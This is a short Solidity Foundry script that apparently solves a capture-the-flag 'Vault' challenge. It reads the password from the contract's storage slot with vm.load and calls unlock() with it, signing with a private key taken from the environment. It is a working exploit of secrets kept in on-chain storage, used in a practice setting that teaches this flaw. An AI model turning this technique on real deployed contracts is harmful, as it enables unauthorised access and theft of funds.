// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

interface IVault {
    function unlock(bytes32 _password) external;
    function locked() external view returns (bool);
}

contract VaultSolve is Script {
    function run(address instance) external {
        uint256 pk = vm.envUint("PRIVATE_KEY");

        vm.startBroadcast(pk);
        bytes32 password = vm.load(instance, bytes32(uint256(1)));
        IVault(instance).unlock(password);
        vm.stopBroadcast();
    }
}
